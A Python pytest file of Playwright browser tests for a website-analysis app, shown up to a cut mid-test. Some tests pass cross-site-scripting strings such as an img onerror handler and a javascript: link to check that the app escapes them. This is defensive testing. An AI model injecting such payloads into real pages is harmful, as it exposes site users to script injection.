"""Real-browser tests of the page's JavaScript and an automated accessibility audit.

The app is served for real (against the throwaway test database); only the analysis API
(/analyze, /compare, /jobs/...) is stubbed per test, so these run offline and never start
a real analysis. They need a Playwright Chromium install: `pytest -m browser`.
"""
import json
import threading

import pytest
from axe_playwright_python.sync_playwright import Axe
from playwright.sync_api import sync_playwright
from werkzeug.serving import make_server

pytestmark = pytest.mark.browser


@pytest.fixture(scope='module')
def base_url(appmod):
    server = make_server('127.0.0.1', 0, appmod.app, threaded=True)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield f'http://127.0.0.1:{server.server_port}'
    server.shutdown()


@pytest.fixture(scope='module')
def browser():
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch()
        yield browser
        browser.close()


@pytest.fixture
def page(browser, base_url, app_ctx):  # app_ctx empties the database, so an account left by an earlier test cannot close the app
    context = browser.new_context()
    page = context.new_page()
    page.errors = []
    page.csp_violations = []
    page.on('pageerror', lambda error: page.errors.append(str(error)))
    # The app sends a strict Content-Security-Policy, so every test doubles as a check that nothing the
    # page does is blocked by it: a violation anywhere fails the test at the end.
    context.expose_function('reportCspViolation', lambda description: page.csp_violations.append(description))
    context.add_init_script("""document.addEventListener('securitypolicyviolation', e =>
        window.reportCspViolation(e.violatedDirective + ' blocked ' + e.blockedURI));""")
    page.goto(base_url)
    # Colors fade over 150ms; axe sampling mid-fade reads blended colors and reports false contrast failures.
    page.add_style_tag(content='*, *::before, *::after { transition: none !important; animation: none !important; }')
    yield page
    context.close()
    assert page.errors == [], 'the page raised JavaScript errors'
    assert page.csp_violations == [], 'the Content-Security-Policy blocked something the page needs'


def let_the_page_finish_loading(request):
    """Call before making the app ask for a login. The page fixture has just opened the app, and its first requests may not
    have been answered yet: one answered after the lock gets a 401, and the page then sends itself to the sign-in page,
    cancelling whatever navigation the test started in the meantime (net::ERR_ABORTED), now and then, on a slow machine."""
    if 'page' in request.fixturenames:
        request.getfixturevalue('page').wait_for_load_state('networkidle')


def stub_json(page, pattern, body, status=200):
    page.route(pattern, lambda route: route.fulfill(
        status=status, content_type='application/json', body=json.dumps(body)))


def check(status, label='A check', detail='Some detail'):
    return {'status': status, 'label': label, 'detail': detail}


FULL_RESULT = {
    'loadTime': 1.2, 'ttfb': 0.3, 'pageWeight': 20000, 'totalWeight': 150000, 'requestCount': 12,
    'headers': {'cacheControl': 'max-age=60', 'contentEncoding': 'gzip'},
    'slowResources': [{'url': 'https://example.com/slow.js', 'loadTime': 2.5}],
    'coreWebVitals': {'lcp': 1800, 'cls': 0.02, 'inp': 90, 'renderedWordCount': 300},
    'pagespeed': None,
    'seo': {'score': 82, 'checks': [check('fail', 'Title'), check('warn', 'Meta'), check('pass', 'Canonical')]},
    'geo': {'score': 64, 'checks': [check('pass', 'Schema')]},
    'recommendations': [{'priority': 1, 'issue': 'Compress images', 'impact': 'Faster loads', 'fix': 'Use WebP'}],
}


def run_analysis(page, result=FULL_RESULT):
    stub_json(page, '**/analyze', {'jobId': 1, 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': result})
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    page.wait_for_selector('#result .result-summary')


# ---- markdown renderer

def render(page, text):
    return page.evaluate("async text => (await import('/static/js/markdown.js')).renderMarkdown(text)", text)


def test_markdown_escapes_html(page):
    html = render(page, '<img src=x onerror=alert(1)> **ok**')
    assert '<img' not in html and '&lt;img' in html and '<strong>ok</strong>' in html


def test_markdown_keeps_only_http_links(page):
    html = render(page, '[bad](javascript:alert(1)) [good](https://example.com/a)')
    assert 'href="javascript' not in html
    assert '<a href="https://example.com/a" target="_blank" rel="noopener noreferrer">good</a>' in html


def test_markdown_lists_headings_and_paragraphs(page):
    html = render(page, '# Title\n\n- one\n- two\n\n1. first\n2. second\n\nplain *text*')
    assert html == ('<h4>Title</h4><ul><li>one</li><li>two</li></ul>'
                    '<ol><li>first</li><li>second</li></ol><p>plain <em>text</em></p>')


def test_markdown_numbering_runs_on_when_bullets_or_blank_lines_split_a_list(page):
    # The model writes "1." for every item and puts a "Fix" bullet under each one.
    html = render(page, '1. Title\n- Fix: a\n1. Description\n- Fix: b\n1. Sitemap')
    assert html == ('<ol><li>Title</li></ol><ul><li>Fix: a</li></ul><ol start="2"><li>Description</li></ol>'
                    '<ul><li>Fix: b</li></ul><ol start="3"><li>Sitemap</li></ol>')
    blank = render(page, '1. one\n\n1. two\n\n1. three')
    assert blank == '<ol><li>one</li></ol><ol start="2"><li>two</li></ol><ol start="3"><li>three</li></ol>'


def test_markdown_numbering_starts_again_after_a_paragraph_or_heading(page):
    html = render(page, '1. one\n2. two\n\nSo much for that.\n\n1. again')
    assert html.endswith('<p>So much for that.</p><ol><li>again</li></ol>')


# ---- history chart

def chart_labels(page, rows):
    return page.evaluate("""async rows => [...(await import('/static/js/charts.js')).renderHistoryChart(rows).querySelectorAll('text')]
        .filter(t => t.getAttribute('y') > 185).map(t => t.textContent)""", rows)


def test_chart_labels_use_times_when_all_runs_share_a_day(page):
    rows = [{'analyzedAt': f'2026-03-04T0{h}:30:00', 'seoScore': 50 + h} for h in range(1, 4)]
    labels = chart_labels(page, rows)
    assert len(labels) == 3 and all(':' in label for label in labels)


def test_chart_labels_are_never_repeated_back_to_back(page):
    rows = [{'analyzedAt': f'2026-03-0{d}T12:00:00', 'seoScore': 60} for d in (1, 1, 1, 2, 2, 2, 3)]
    labels = chart_labels(page, rows)
    assert all(a != b for a, b in zip(labels, labels[1:], strict=False))


def test_chart_breaks_the_line_where_a_score_is_missing(page):
    rows = [{'analyzedAt': f'2026-03-0{d}T12:00:00', 'seoScore': 70 if d != 2 else None} for d in (1, 2, 3)]
    path = page.evaluate("""async rows => (await import('/static/js/charts.js')).renderHistoryChart(rows)
        .querySelector('path').getAttribute('d')""", rows)
    assert path.count('M') == 2 and 'L' not in path


# ---- analyze flow and polling

def test_analysis_renders_summary_stats_and_checks(page):
    run_analysis(page)
    text = page.inner_text('#result')
    assert '82' in text and 'Compress images' in text and 'slow.js' in text
    assert page.locator('#result details.check-group-fail').get_attribute('open') is not None
    assert page.locator('#result details.check-group-pass').first.get_attribute('open') is None


def test_analysis_explains_missing_chromium(page):
    result = {**FULL_RESULT, 'coreWebVitals': {'lcp': None, 'cls': None, 'inp': None,
                                               'unavailableReason': 'Run "playwright install chromium"'}}
    run_analysis(page, result)
    assert 'playwright install chromium' in page.inner_text('#result')


def test_analysis_error_is_shown_and_the_button_recovers(page):
    stub_json(page, '**/analyze', {'jobId': 1, 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'error', 'error': 'That site is unreachable'})
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    page.wait_for_selector('#result >> text=unreachable')
    assert page.locator('#myForm button[type=submit]').is_enabled()


def test_polling_shows_progress_then_finishes(page):
    answers = iter([
        {'jobId': 1, 'status': 'running', 'stage': 'Fetching the page'},
        {'jobId': 1, 'status': 'running', 'stage': 'Writing recommendations'},
        {'jobId': 1, 'status': 'done', 'result': {'ok': True}},
    ])
    page.route('**/jobs/1', lambda route: route.fulfill(
        content_type='application/json', body=json.dumps(next(answers))))
    seen = page.evaluate("""async () => {
        const { pollJob } = await import('/static/js/reports.js');
        const stages = [];
        const result = await pollJob(1, { intervalMs: 10, onProgress: s => stages.push(s) });
        return { stages, result };
    }""")
    assert seen == {'stages': ['Fetching the page', 'Writing recommendations'], 'result': {'ok': True}}


def test_polling_gives_up_only_when_progress_stalls(page):
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'running', 'stage': 'Stuck'})
    message = page.evaluate("""async () => {
        const { pollJob } = await import('/static/js/reports.js');
        try { await pollJob(1, { intervalMs: 10, stallMs: 150 }); } catch (e) { return e.message; }
    }""")
    assert 'stopped making progress' in message


def test_polling_keeps_going_while_the_stage_keeps_changing(page):
    counter = {'n': 0}

    def respond(route):
        counter['n'] += 1
        body = ({'jobId': 1, 'status': 'done', 'result': 'finished'} if counter['n'] > 12
                else {'jobId': 1, 'status': 'running', 'stage': f'Step {counter["n"]}'})
        route.fulfill(content_type='application/json', body=json.dumps(body))

    page.route('**/jobs/1', respond)
    # 12 polls at ~30ms is longer than stallMs, but the stage changes every poll.
    assert page.evaluate("async () => (await import('/static/js/reports.js')).pollJob(1, { intervalMs: 30, stallMs: 200 })") == 'finished'


# ---- compare

def choose_tab(page, name):
    """Open a section; on a narrow screen the sections are in a menu that has to be opened first."""
    if page.is_visible('.nav-toggle') and not page.is_visible(f'#tab-{name}'):
        page.click('.nav-toggle')
    page.click(f'#tab-{name}')


def run_compare(page, results, summary=None):
    stub_json(page, '**/compare', {'jobId': 2, 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/2', {'jobId': 2, 'status': 'done', 'result': {'results': results, 'summary': summary}})
    choose_tab(page, 'compare')
    page.fill('#compareUrls', 'https://a.example, https://b.example')
    page.click('#compareForm button[type=submit]')
    page.wait_for_selector('#compareResult .compare-grid')


def entry(url, seo, geo, **extra):
    return {'url': url, 'result': {'seo': {'score': seo}, 'geo': {'score': geo}, 'pagespeed': None, **extra}}


def test_compare_marks_winners_and_failed_sites(page):
    run_compare(page, [entry('https://a.example', 90, 40), entry('https://b.example', 70, 80),
                       {'url': 'https://c.example', 'error': 'unreachable'}],
                summary='**A** wins on SEO')
    assert page.locator('.compare-card').count() == 3
    assert page.locator('.compare-card-failed').count() == 1
    assert 'unreachable' in page.inner_text('.compare-card-failed')
    assert '<strong>A</strong>' in page.inner_html('.compare-summary')


def test_compare_notes_partial_sites_and_a_lone_survivor(page):
    run_compare(page, [entry('https://a.example', 90, 40, partial={'message': 'blocked'}),
                       {'url': 'https://b.example', 'error': 'unreachable'}])
    assert 'blocked our scanner' in page.inner_text('#compareResult')
    assert 'nothing to compare' in page.inner_text('#compareResult')


def test_compare_escapes_hostile_urls(page):
    run_compare(page, [{'url': '<img src=x onerror=window.pwned=1>', 'error': '<b>bad</b>'},
                       entry('https://b.example', 70, 80)])
    assert page.evaluate('window.pwned') is None
    assert page.locator('#compareResult b').count() == 0


# ---- tabs

def test_tabs_support_arrow_key_navigation(page):
    page.focus('#tab-analyze')
    page.keyboard.press('ArrowRight')
    page.wait_for_selector('#tab-dashboard[aria-selected=true]')  # the tab switches on the hashchange event
    assert page.is_visible('#panel-dashboard') and not page.is_visible('#panel-analyze')
    page.keyboard.press('End')
    page.wait_for_selector('#tab-ask[aria-selected=true]')
    assert page.is_visible('#panel-ask') and not page.is_visible('#panel-dashboard')


# ---- accessibility (axe-core: WCAG 2.x A/AA)

def violations(page):
    options = {'runOnly': {'type': 'tag', 'values': ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa']}}
    results = Axe().run(page, options=options)
    return [f'{v["id"]}: {v["help"]} -> {[n["target"] for n in v["nodes"]][:3]}'
            for v in results.response['violations']]


@pytest.mark.parametrize('tab', ['analyze', 'ask', 'compare', 'dashboard', 'visibility'])
def test_each_tab_has_no_axe_violations(page, tab):
    page.click(f'#tab-{tab}')
    assert violations(page) == []


def test_results_have_no_axe_violations(page):
    run_analysis(page)
    assert violations(page) == []


def test_compare_results_have_no_axe_violations(page):
    run_compare(page, [entry('https://a.example', 90, 40), {'url': 'https://b.example', 'error': 'unreachable'}],
                summary='- one\n- two')
    assert violations(page) == []


def test_dark_mode_has_no_axe_violations(page):
    page.click('[data-theme-toggle]')
    run_analysis(page)
    assert violations(page) == []


# ---- reports: reload, permalinks, export

def stub_queue(page, reported='abc123', cached=False):
    stub_json(page, '**/analyze', {'jobId': 1, 'reportId': reported, 'status': 'done' if cached else 'queued',
                                   **({'cached': True} if cached else {})}, 200 if cached else 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': FULL_RESULT})


def submit_analysis(page):
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    page.wait_for_selector('#result .result-summary')


def test_running_analysis_moves_the_address_to_its_report_link(page):
    stub_queue(page)
    submit_analysis(page)
    assert page.url.endswith('/r/abc123')


def test_opening_a_finished_report_link_shows_it_with_the_url_filled_in(page, base_url):
    stub_json(page, '**/reports/abc123', {'jobId': 1, 'reportId': 'abc123', 'type': 'analyze', 'status': 'done',
                                          'result': {**FULL_RESULT, 'url': 'https://shared.example'}})
    page.goto(f'{base_url}/r/abc123')
    page.wait_for_selector('#result .result-summary')
    assert page.input_value('#param') == 'https://shared.example'
    assert 'Compress images' in page.inner_text('#result')


def test_reloading_during_an_analysis_resumes_it(page, base_url):
    stub_json(page, '**/reports/abc123', {'jobId': 1, 'reportId': 'abc123', 'type': 'analyze', 'status': 'running',
                                          'stage': 'Fetching the page'})
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': FULL_RESULT})
    page.goto(f'{base_url}/r/abc123')
    page.wait_for_selector('#result .result-summary')


def test_a_shared_compare_report_opens_the_compare_tab(page, base_url):
    stub_json(page, '**/reports/cmp1', {'jobId': 2, 'reportId': 'cmp1', 'type': 'compare', 'status': 'done',
                                        'result': {'results': [entry('https://a.example', 90, 40),
                                                               entry('https://b.example', 70, 80)], 'summary': None}})
    page.goto(f'{base_url}/r/cmp1')
    page.wait_for_selector('#compareResult .compare-grid')
    assert page.is_visible('#panel-compare')


def test_unknown_or_failed_reports_explain_themselves(page, base_url):
    page.goto(f'{base_url}/r/doesnotexist')
    page.wait_for_selector('#result .error')
    assert 'not found' in page.inner_text('#result').lower()
    stub_json(page, '**/reports/bad1', {'jobId': 3, 'reportId': 'bad1', 'type': 'analyze', 'status': 'error',
                                        'error': 'The site did not respond in time.'})
    page.goto(f'{base_url}/r/bad1')
    page.wait_for_selector('#result .error')
    assert 'did not respond' in page.inner_text('#result')


def test_report_toolbar_offers_link_json_and_pdf(page):
    stub_queue(page)
    submit_analysis(page)
    assert page.get_attribute('.report-toolbar a', 'href') == '/reports/abc123?download=1'
    page.evaluate('() => { window.__printed = 0; window.print = () => { window.__printed++; }; }')
    page.click('text=Save as PDF')
    assert page.evaluate('window.__printed') == 1
    page.context.grant_permissions(['clipboard-read', 'clipboard-write'])
    page.click('text=Copy link')
    page.wait_for_selector('text=Link copied')
    assert page.evaluate('navigator.clipboard.readText()').endswith('/r/abc123')


def test_a_reused_analysis_says_so_and_can_be_rerun(page):
    bodies = []

    def analyze(route):
        bodies.append(route.request.post_data_json)
        route.fulfill(content_type='application/json', status=200,
                      body=json.dumps({'jobId': 1, 'reportId': 'abc123', 'status': 'done', 'cached': True}))

    page.route('**/analyze', analyze)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done',
                                  'result': {**FULL_RESULT, 'analyzedAt': '2026-03-04T10:00:00'}})
    submit_analysis(page)
    assert 'reused' in page.inner_text('.report-toolbar')
    page.click('text=Run a fresh analysis')
    page.wait_for_timeout(400)
    assert bodies[0]['refresh'] is False and bodies[1]['refresh'] is True


def test_toolbar_has_no_axe_violations(page):
    stub_queue(page)
    submit_analysis(page)
    assert violations(page) == []


# ---- narrow screens (320px, the smallest phones)

def has_horizontal_scroll(page):
    return page.evaluate('document.documentElement.scrollWidth > document.documentElement.clientWidth')


PARTIAL = {**FULL_RESULT,
           'partial': {'message': 'Our scanner was blocked: the site refused automated access (HTTP 403). '
                                  'This is a partial analysis built from Google PageSpeed Insights.'},
           'ttfb': None, 'loadTime': None, 'pageWeight': None, 'totalWeight': None, 'requestCount': None,
           'slowResources': [], 'recommendations': [],
           'coreWebVitals': {'lcp': None, 'cls': None, 'inp': None}}

LONG_URL = 'https://a-very-long-subdomain.example.com/' + 'deeply/nested/path/' * 6 + 'file.js?token=' + 'x' * 60


@pytest.fixture
def narrow(page):
    page.set_viewport_size({'width': 320, 'height': 700})
    return page


def test_narrow_analysis_does_not_scroll_sideways(narrow):
    run_analysis(narrow, {**FULL_RESULT, 'slowResources': [{'url': LONG_URL, 'loadTime': 3.1}]})
    assert not has_horizontal_scroll(narrow)


def test_narrow_partial_banner_does_not_scroll_sideways(narrow):
    run_analysis(narrow, PARTIAL)
    assert narrow.is_visible('.partial-banner') and not has_horizontal_scroll(narrow)


def test_narrow_failed_run_alert_does_not_scroll_sideways(narrow):
    stub_json(narrow, '**/analyze', {'error': 'x' * 40 + ' https://' + 'y' * 90}, 400)
    narrow.fill('#param', 'https://example.com')
    narrow.click('#myForm button[type=submit]')
    narrow.wait_for_selector('#result .error')
    assert not has_horizontal_scroll(narrow)


def test_narrow_compare_cards_and_markdown_do_not_scroll_sideways(narrow):
    summary = ('## Verdict\n\n- ' + 'a long list item that goes on ' * 4 + '\n- see [docs](https://example.com/'
               + 'p' * 80 + ')\n\n1. one\n2. two\n\n`' + 'c' * 70 + '`')
    run_compare(narrow, [entry('https://a.example', 90, 40, partial={'message': 'blocked'}),
                         {'url': LONG_URL, 'error': 'The site did not respond in time. ' + 'z' * 70}],
                summary=summary)
    assert not has_horizontal_scroll(narrow)


def test_narrow_toolbar_wraps(narrow):
    stub_queue(narrow)
    submit_analysis(narrow)
    assert not has_horizontal_scroll(narrow)


def test_narrow_dashboard_does_not_scroll_sideways(narrow):
    choose_tab(narrow, 'dashboard')
    assert not has_horizontal_scroll(narrow)


def test_narrow_compare_badge_labels_stay_on_one_line(narrow):
    run_compare(narrow, [entry('https://a.example', 90, 40), entry('https://b.example', 70, 80)])
    heights = narrow.evaluate("""() => [...document.querySelectorAll('.compare-card .score-badge-label')]
        .map(el => el.getClientRects().length * el.getClientRects()[0].height / parseFloat(getComputedStyle(el).fontSize))""")
    assert max(heights) < 1.6  # a wrapped label would be two lines (more than twice its font size) tall


def open_overview(page, rows, **site):
    latest, previous = rows[-1], rows[-2] if len(rows) > 1 else None
    stub_json(page, '**/overview', [{'url': 'https://example.com', 'runs': len(rows), 'analyzedAt': latest['analyzedAt'],
                                     'reportId': None, 'failingChecks': 2, 'tracked': False, 'budget': {},
                                     'latest': latest, 'previous': previous, **site}])
    stub_json(page, '**/history?*', rows)
    page.click('#tab-dashboard')
    page.wait_for_selector('.history-row')


def test_history_rows_link_to_their_full_report(page):
    open_overview(page, [
        {'id': 1, 'analyzedAt': '2026-03-04T10:00:00', 'loadTime': 1.2, 'seoScore': 80, 'geoScore': 60,
         'pagespeedScore': None, 'reportId': 'abc123'},
        {'id': 2, 'analyzedAt': '2026-03-05T10:00:00', 'loadTime': 1.1, 'seoScore': 82, 'geoScore': 61,
         'pagespeedScore': None, 'reportId': None}])
    assert page.locator('.history-row-link').count() == 1
    assert page.get_attribute('.history-row-link', 'href') == '/r/abc123'


def test_runs_that_did_not_see_the_page_are_tagged_on_the_dashboard(page):
    rows = two_runs()
    open_overview(page, [rows[0], {**rows[1], 'problem': 'not_found'}], problem='not_found')
    assert [row.locator('.run-flag').count() for row in page.locator('.history-row').all()] == [1, 0]  # newest first
    assert page.locator('.history-row .run-flag').inner_text() == 'Not found page'
    assert page.locator('.sites-overview .run-flag').inner_text() == 'Not found page'
    assert violations(page) == []


def two_runs():
    base = {'loadTime': 1.2, 'ttfb': 0.3, 'totalWeight': 150000, 'requestCount': 12, 'pagespeedScore': None,
            'geoScore': 60, 'a11yScore': 90, 'cls': 0.02, 'inp': 90, 'reportId': None}
    return [{**base, 'id': 1, 'analyzedAt': '2026-03-04T10:00:00', 'seoScore': 80, 'lcp': 2000},
            {**base, 'id': 2, 'analyzedAt': '2026-03-05T10:00:00', 'seoScore': 76, 'lcp': 3000}]


def test_the_overview_says_what_moved_and_charts_each_measurement(page):
    open_overview(page, two_runs())
    tiles = page.inner_text('.kpi-grid')
    assert 'down 4, worse' in tiles and 'no change' in tiles and 'no earlier run to compare' in tiles
    charts = page.locator('.metric-chart svg')
    assert charts.count() == 4
    lcp = charts.first.get_attribute('aria-label')
    assert 'latest 3000 ms' in lcp and 'typical (p75) 3000 ms' in lcp and 'Google "good" 2500 ms' in lcp


def test_the_overview_draws_your_budget_instead_of_the_default_target(page):
    open_overview(page, two_runs(), tracked=True, budget={'lcp': 1500, 'requests': 10})
    labels = [c.get_attribute('aria-label') for c in page.locator('.metric-chart svg').all()]
    assert 'your budget 1500 ms' in labels[0] and 'your budget 10' in labels[3]


def test_the_overview_of_a_new_account_points_at_analyze(page):
    stub_json(page, '**/overview', [])
    page.click('#tab-dashboard')
    page.click('#overview a[href="#analyze"]')
    page.wait_for_selector('#param', state='visible')  # the tab switches on hashchange, just after the click


def test_the_sections_are_a_sidebar_on_a_wide_screen_and_a_menu_on_a_narrow_one(page):
    page.set_viewport_size({'width': 1280, 'height': 800})
    first, second = (page.locator(f'#tab-{name}').bounding_box() for name in ('analyze', 'ask'))
    assert second['y'] > first['y'] and first['x'] == second['x'] and not page.is_visible('.nav-toggle')
    page.set_viewport_size({'width': 700, 'height': 800})
    assert page.is_visible('.nav-toggle') and not page.is_visible('#tab-ask')
    page.click('.nav-toggle')
    assert page.get_attribute('.nav-toggle', 'aria-expanded') == 'true' and page.is_visible('[data-theme-toggle]')
    page.keyboard.press('Escape')
    assert not page.is_visible('#tab-ask') and page.get_attribute('.nav-toggle', 'aria-expanded') == 'false'
    page.click('.nav-toggle')
    page.click('#tab-ask')
    page.wait_for_selector('#panel-ask', state='visible')
    assert not page.is_visible('#tab-ask')  # choosing a section closes the menu


def test_one_run_shows_figures_against_targets_and_offers_a_second(page):
    open_overview(page, two_runs()[1:])
    detail = page.inner_text('.site-detail')
    assert 'over Google "good" 2500 ms' in detail and 'One run so far' in detail
    assert page.locator('.metric-chart').count() == 0 and page.locator('.history-chart').count() == 0
    sent = []
    page.route('**/analyze', lambda route: (sent.append(route.request.post_data_json), route.fulfill(
        status=202, content_type='application/json', body=json.dumps({'jobId': 1, 'status': 'queued'}))))
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': FULL_RESULT})
    page.click('.run-again')
    page.wait_for_selector('#result .result-summary')
    assert sent == [{'param_name': 'https://example.com', 'refresh': True}]  # a new scan, not the reused report


def test_a_suggested_question_is_asked(page):
    asked = []
    page.route('**/ask', lambda route: (asked.append(route.request.post_data_json['question']), route.fulfill(
        content_type='application/json', body=json.dumps({'answer': 'Start with the title.'}))))
    page.click('#tab-ask')
    page.click('.ask-suggestions >> text=What should I fix first?')
    page.wait_for_selector('text=Start with the title.')
    assert asked == ['What should I fix first?']


def test_compare_sets_the_measurements_side_by_side(page):
    first, second = entry('https://a.example', 90, 40), entry('https://b.example', 70, 80)
    first['result'].update(loadTime=1.0, requestCount=40)
    second['result'].update(loadTime=2.5, requestCount=12)
    run_compare(page, [first, second])
    rows = page.locator('.compare-measures tbody tr')
    assert '1.00 s lowest' in rows.filter(has_text='Load time').inner_text()
    assert '12 lowest' in rows.filter(has_text='Requests').inner_text()
    assert violations(page) == []


def network_of(count):
    requests = [{'url': f'https://example.com/assets/file{i}.js', 'type': 'script', 'status': 200, 'start': i * 10,
                 'duration': 40, 'bytes': 1000} for i in range(count)]
    requests[0].update(url='https://example.com/<img src=x onerror=alert(1)>', type='image', status=404, bytes=3000)
    return {'totalRequests': count, 'totalBytes': (count - 1) * 1000 + 3000, 'failedRequests': 0,
            'byType': [{'type': 'script', 'count': count - 1, 'bytes': (count - 1) * 1000},
                       {'type': 'image', 'count': 1, 'bytes': 3000}],
            'requests': requests}


def test_a_report_shows_weight_by_type_and_a_waterfall(page):
    run_analysis(page, {**FULL_RESULT, 'network': network_of(30)})
    weight = page.inner_text('.weight-table')
    assert 'Scripts' in weight and 'Images' in weight and '91%' in weight
    rows = page.locator('.waterfall tbody tr')
    assert rows.count() == 25 and 'HTTP 404' in rows.first.inner_text()
    assert page.locator('.waterfall img').count() == 0  # the address is text, never markup
    page.click('.network-more')
    assert rows.count() == 30 and page.locator('.network-more').count() == 0
    assert violations(page) == []


def test_the_overview_shows_the_latest_waterfall(page):
    stub_json(page, '**/network?*', network_of(3))
    open_overview(page, two_runs())
    assert page.locator('.site-detail .waterfall tbody tr').count() == 3


def test_narrow_waterfall_does_not_scroll_the_page_sideways(narrow):
    run_analysis(narrow, {**FULL_RESULT, 'network': network_of(5)})
    assert not has_horizontal_scroll(narrow)


# ---- login and the read-only shared-report view

EMAIL, PASSWORD = 'alice@example.com', 'correct horse battery'


@pytest.fixture
def locked_server(app_ctx, base_url, request):
    let_the_page_finish_loading(request)
    app_ctx.create_user(EMAIL, PASSWORD)  # once an account exists, the app needs a login
    return base_url


def sign_in_through_the_form(page, password=PASSWORD):
    page.fill('#email', EMAIL)
    page.fill('#password', password)
    page.click('button[type=submit]')


def test_login_page_has_no_axe_violations(page, locked_server):
    page.goto(f'{locked_server}/login')
    assert violations(page) == []


def test_login_page_has_no_axe_violations_in_dark_mode(page, locked_server):
    page.goto(f'{locked_server}/login')
    page.click('[data-theme-toggle]')
    assert violations(page) == []


def test_wrong_password_shows_an_alert_and_the_right_one_opens_the_app(page, locked_server):
    page.goto(locked_server)
    page.click('.nav-cta')  # the landing page's Sign in button
    page.wait_for_url('**/login')
    sign_in_through_the_form(page, 'wrong')
    assert 'do not match' in page.inner_text('[role=alert]')
    assert page.input_value('#email') == EMAIL  # the email is kept so only the password is retyped
    page.fill('#password', PASSWORD)
    page.click('button[type=submit]')
    page.wait_for_selector('#tab-analyze')
    assert page.is_visible('text=Sign out') and page.is_visible(f'text={EMAIL}')


def test_an_expired_login_sends_the_user_to_sign_in(page, locked_server):
    page.goto(locked_server + '/login')
    sign_in_through_the_form(page)
    page.wait_for_selector('#tab-analyze')
    page.wait_for_load_state('networkidle')  # the page's own startup requests refresh the session cookie
    page.context.clear_cookies()
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    page.wait_for_url('**/login?next=*')


def test_a_shared_report_shows_only_the_report_to_a_visitor(page, locked_server, app_ctx):
    job = app_ctx._new_job('analyze', 'https://example.com')
    job.status = 'done'
    job.result_data = json.dumps({**FULL_RESULT, 'url': 'https://example.com'})
    app_ctx.db.session.commit()
    page.goto(f'{locked_server}/r/{job.public_id}')
    page.wait_for_selector('#result .result-summary')
    assert not page.is_visible('.tabs') and not page.is_visible('#myForm')
    assert page.is_visible('text=Sign in')
    assert page.is_visible('.report-toolbar')
    assert violations(page) == []


def test_account_page_changes_the_password_and_has_no_axe_violations(page, locked_server):
    page.goto(locked_server + '/login')
    sign_in_through_the_form(page)
    page.click(f'text={EMAIL}')
    page.wait_for_selector('#current')
    assert violations(page) == []
    page.click('[data-theme-toggle]')
    assert violations(page) == []
    page.fill('#current', PASSWORD)
    page.fill('#new', 'a much longer passphrase')
    page.fill('#confirm', 'a much longer passphrase')
    page.click('text=Change password')
    assert 'Password changed' in page.inner_text('[role=status]')


# ---- screen reader support (what the accessibility tree and live regions say)

def announced(page):
    return page.evaluate("document.getElementById('announcer').textContent")


def wait_announced(page, fragment):
    page.wait_for_function("fragment => document.getElementById('announcer').textContent.includes(fragment)", arg=fragment)


def test_a_live_region_exists_before_anything_happens(page):
    region = page.locator('#announcer')
    assert region.get_attribute('role') == 'status' and region.get_attribute('aria-live') == 'polite'
    assert announced(page) == ''


def test_starting_and_finishing_an_analysis_are_announced(page):
    stub_json(page, '**/analyze', {'jobId': 1, 'reportId': 'abc123', 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': FULL_RESULT})
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    wait_announced(page, 'Analysis complete for example.com')
    message = announced(page)
    assert 'Overall score 73 out of 100' in message and '1 failing' in message


def test_focus_moves_to_the_results_heading_when_an_analysis_finishes(page):
    run_analysis(page, {**FULL_RESULT, 'url': 'https://example.com'})
    assert page.evaluate('document.activeElement.className') == 'result-summary-url'
    assert page.evaluate('document.activeElement.tagName') == 'H2'


def test_a_keyboard_only_user_can_run_an_analysis_from_the_url_field(page):
    stub_json(page, '**/analyze', {'jobId': 1, 'reportId': 'abc123', 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/1', {'jobId': 1, 'status': 'done', 'result': FULL_RESULT})
    page.focus('#param')
    page.keyboard.type('https://example.com')
    page.keyboard.press('Enter')
    page.wait_for_selector('#result .result-summary')
    assert page.evaluate("document.activeElement.closest('#result') !== null")


def test_errors_are_announced_as_alerts(page):
    stub_json(page, '**/analyze', {'error': 'Limit reached'}, 429)
    page.fill('#param', 'https://example.com')
    page.click('#myForm button[type=submit]')
    page.wait_for_selector('#result [role=alert]')
    assert 'Limit reached' in page.inner_text('#result [role=alert]')


def test_results_read_sensibly_to_a_screen_reader(page):
    run_analysis(page)
    snapshot = page.locator('#result').aria_snapshot()
    assert 'heading "https://example.com" [level=2]' in snapshot
    assert 'Overall score' in snapshot and 'out of 100' in snapshot
    assert 'Needs attention 1 check' in snapshot
    assert 'Priority 1' in snapshot
    assert 'group "Scores"' in snapshot and 'SEO' in snapshot and '82' in snapshot  # each score is a row of words and numbers
    assert 'Good' in snapshot


def test_compare_has_headings_and_says_which_score_is_highest(page):
    run_compare(page, [entry('https://a.example', 90, 40), entry('https://b.example', 70, 80)])
    snapshot = page.locator('#compareResult').aria_snapshot()
    assert 'heading "Comparison results" [level=2]' in snapshot
    assert 'heading "https://a.example" [level=3]' in snapshot
    assert '(highest)' in page.inner_text('.compare-card >> nth=0') + page.inner_html('.compare-card >> nth=0')
    wait_announced(page, 'Comparison complete. 2 of 2 sites analyzed')
    assert page.evaluate('document.activeElement.textContent') == 'Comparison results'


def test_the_history_chart_has_a_text_alternative(page):
    open_overview(page, [
        {'id': 1, 'analyzedAt': '2026-03-04T10:00:00', 'loadTime': 1.2, 'seoScore': 80, 'geoScore': 60,
         'pagespeedScore': None, 'reportId': None},
